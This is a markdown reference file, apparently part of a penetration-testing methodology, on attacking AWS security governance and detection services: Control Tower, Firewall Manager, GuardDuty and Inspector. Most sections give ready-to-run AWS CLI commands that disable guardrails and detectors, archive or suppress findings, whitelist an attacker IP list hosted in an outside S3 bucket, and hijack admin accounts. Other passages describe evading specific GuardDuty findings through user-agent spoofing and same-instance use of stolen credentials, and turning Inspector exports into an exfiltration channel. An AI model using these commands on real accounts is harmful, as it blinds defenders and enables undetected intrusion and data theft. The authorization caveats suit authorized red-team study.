
# Cloud AWS Security & Detection — Control Tower, Firewall Manager, GuardDuty & Inspector

ROE/severity caveats: see `references/security-detection-logging.md` (and `cloud-aws-methodology`). Companion reference: `references/security-detection-posture-edge.md`.

## Control Tower

Control Tower is a multi-account governance layer: it applies
pre-defined **guardrails** (built on Config, CloudTrail, IAM SSO, and
Service Catalog) across every account in an AWS
Organization from one place, and provisions new accounts via **Account
Factory** (which runs CloudFormation templates — itself a potential
privesc/post-exploitation vector if that provisioning capability is
reachable).

```bash
# Requires org enumeration first
aws controltower list-enabled-controls --target-identifier arn:aws:organizations::<acc_id>:ou/<ou-id>
```

### Evading Control Tower guardrails

With sufficient `controltower:*` permissions, a specific guardrail can
be turned off for a target account or OU rather than touching the
underlying Config/CloudTrail resources it depends on directly:

```bash
aws controltower disable-control --control-identifier <arn_control_id> --target-identifier <arn_account>
aws controltower enable-control --control-identifier <arn_control_id> --target-identifier <arn_account>
```

This is quieter than disabling Config or CloudTrail outright (it
targets one guardrail on one account/OU) but has the same authorization
bar — it's org-wide governance, not a per-resource setting.

## Firewall Manager

Firewall Manager centrally manages **WAF, Shield Advanced, VPC security
groups/NACLs, Network Firewall, Route 53 Resolver DNS Firewall, and
third-party firewalls** across every account in an Organization from one
policy set, auto-extending to newly added resources. It requires AWS
Organizations + a designated default administrator account + AWS Config
enabled to function.

```bash
aws fms get-admin-account
aws fms list-policies
aws fms get-policy --policy-id <value>
aws fms get-violation-details --policy-id <value> --member-account <value> --resource-id <value> --resource-type <value>
```

### Evading/tampering with Firewall Manager

> [!CAUTION]
> Same authorization bar as CloudTrail/CloudWatch. Firewall Manager
> policies are frequently the org-wide security-group/WAF baseline —
> weakening one can affect every account, not just the target.

```bash
# Take over or remove the default administrator association
aws fms associate-admin-account --admin-account <value>
aws fms disassociate-admin-account
aws fms put-admin-account --admin-account <value>

# Delete or rewrite a policy — e.g. swap in a permissive security group
aws fms delete-policy --policy-id <value>
aws fms put-policy --policy <value>

# Kill the SNS channel Firewall Manager uses for alerting
aws fms delete-notification-channel
```

A rewritten `SECURITY_GROUPS_COMMON` policy pointing at an
attacker-controlled, wide-open security group and applied
organization-wide is a bulk detection-control bypass.

## GuardDuty

GuardDuty analyses CloudTrail management/S3-data events, VPC Flow Logs, EKS
audit/system logs, and DNS query logs. Findings are visible in the
console for 90 days and can be forwarded to CloudWatch Events/EventBridge.

> [!IMPORTANT]
> **Disabling** the GuardDuty detector stops monitoring immediately *and
> deletes existing findings*. **Stopping** monitoring without disabling
> the detector preserves existing findings, with (still significant)
> implications for a client's visibility.

Finding categories to recognize (what you're trying not to trip): reconnaissance (unusual API activity,
port scanning, failed logins), instance compromise (crypto-mining,
C2 beaconing, DGA domains, credential use from an external IP),
account compromise (unusual geolocation/anonymizing proxy,
CloudTrail-disable attempts, password-policy weakening), and bucket
compromise (anomalous S3 API activity, access from known-bad IPs).

```bash
aws guardduty list-detectors
aws guardduty get-detector --detector-id <id>
aws guardduty list-findings --detector-id <id>
aws guardduty get-findings --detector-id <id> --finding-ids <id>
aws guardduty list-ip-sets --detector-id <id>
aws guardduty list-filters --detector-id <id>
```

### General guidance before using any found credential

Before using any credential in an environment with GuardDuty enabled,
profile the legitimate principal's behavior first (usage times,
geolocation/ISP, user-agent/calling service, permissions regularly
exercised) and mimic it as closely as possible — same hours, same
approximate location, same permission set, minimal and slow API calls
if noisy actions (like bulk CloudTrail log downloads) are unavoidable.

### Evading/tampering with GuardDuty

> [!CAUTION]
> Same authorization bar as above. Disabling GuardDuty also destroys
> the client's existing findings — a destructive,
> hard-to-reverse action that should not be taken lightly even with
> general engagement authorization.

```bash
# guardduty:UpdateDetector — disable outright, or disable a specific data source
aws guardduty update-detector --detector-id <detector-id> --no-enable
aws guardduty update-detector --detector-id <detector-id> --data-sources S3Logs={Enable=false}

# guardduty:CreateFilter — auto-archive matching findings instead of disabling the detector
aws guardduty create-filter --detector-id <detector-id> --name <filter-name> \
  --finding-criteria file:///tmp/criteria.json --action ARCHIVE

# iam:PutRolePolicy + guardduty:CreateIPSet/UpdateIPSet — add your own IP to the trusted list
aws guardduty update-ip-set --detector-id <detector-id> --activate --ip-set-id <ip-set-id> \
  --location https://some-bucket.s3-eu-west-1.amazonaws.com/attacker.csv

# guardduty:DeletePublishingDestination — stop findings reaching their export target
aws guardduty delete-publishing-destination --detector-id <detector-id> --destination-id <dest-id>
```

> [!NOTE]
> Deleting the publishing destination does **not** stop GuardDuty from
> generating findings or showing them in-console — it only stops the
> S3 export. Findings visible to anyone still checking the GuardDuty
> console directly are unaffected.

### Specific finding-type blind spots

Check the finding types relevant to the current technique before acting.
Two examples:

- **`PenTest:IAMUser/KaliLinux`** — detected purely by the API request's
  **user-agent string**. Changing the user agent (patch `botocore`'s
  `session.py`, proxy AWS CLI traffic through an interception tool and
  rewrite the header, or simply operate from an OS that doesn't ship a
  recognizable pentest-tool user agent) avoids the alert.
- **`UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`** —
  triggers when EC2 instance-metadata credentials are used from outside
  the instance (`.OutsideAWS`) or from a *different* EC2 instance within
  the same account (`.InsideAWS`). Using the exfiltrated credentials
  from the **same instance** they were pulled from raises no alert.

## Inspector

Inspector continuously scans EC2 instances, ECR images, and Lambda
functions/layers for package, code, and network-exposure
vulnerabilities, producing Active/Closed/Suppressed findings and
optional SBOM exports. Its findings can point toward compromise paths, and
its reporting pipeline can be selectively blinded once inside.

```bash
aws inspector2 list-findings
aws inspector2 list-coverage
aws inspector2 get-configuration
aws inspector2 describe-organization-configuration
```

### Evading/tampering with Inspector

> [!CAUTION]
> Same authorization bar as above.

```bash
# inspector2:CreateFilter / UpdateFilter — suppress findings instead of fixing them
aws inspector2 create-filter --action SUPPRESS --filter-criteria <value> --name <value>

# inspector2:Disable — stop scanning specific resource types on specific accounts
aws inspector2 disable --account-ids <value> --resource-types EC2 ECR LAMBDA LAMBDA_CODE

# inspector2:DisableDelegatedAdminAccount + EnableDelegatedAdminAccount (+ Organizations
# deregister/enable-service-access + iam:CreateServiceLinkedRole) — full takeover of the
# delegated-admin role that controls org-wide scan configuration
aws inspector2 disable-delegated-admin-account --delegated-admin-account-id <value>

# inspector2:AssociateMember / DisassociateMember — drop specific accounts out of scanning scope
aws inspector2 disassociate-member --account-id <value>
```

Inspector's export functionality (`CreateFindingsReport`,
`CreateSBOMReport`) can also be pointed at an attacker-controlled S3
bucket + KMS key, turning the service's own reporting feature into a
vulnerability-intel exfiltration channel from the victim account. Watch
for the same shape in any AWS service with a configurable export
destination (GuardDuty publishing destinations and WAF logging
configuration have the same pattern).
